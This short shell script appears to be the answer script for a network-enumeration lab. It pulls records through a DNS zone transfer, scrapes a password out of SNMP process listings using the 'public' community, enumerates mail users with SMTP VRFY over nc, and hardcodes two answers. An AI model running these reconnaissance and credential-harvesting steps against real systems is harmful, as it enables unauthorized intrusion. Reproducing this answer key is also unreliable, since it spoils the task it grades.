echo "names=$(dig @127.0.0.1 lantern.lab axfr | grep TXT | cut -d. -f1)"
echo "state=$(snmpwalk -v2c -c public localhost 1.3.6.1.2.1.25.4.2.1.5 | grep -o 'password [^"]*' | cut -d' ' -f2)"
while read -r p; do { sleep 0.3; echo "VRFY $p"; sleep 0.4; echo QUIT; } | nc -w 3 localhost 25 | grep -q ^252 && echo "mail=$p"; done < /srv/brochures/three-names.txt
echo "exports=c"
echo "alarm=$(grep AXFR /var/log/named/queries.log | grep -v '10.13.37.20#' | grep -o '10.13.37[^#]*')"
# These are worked out from the lesson, not from the machine.
echo "remote=1423"
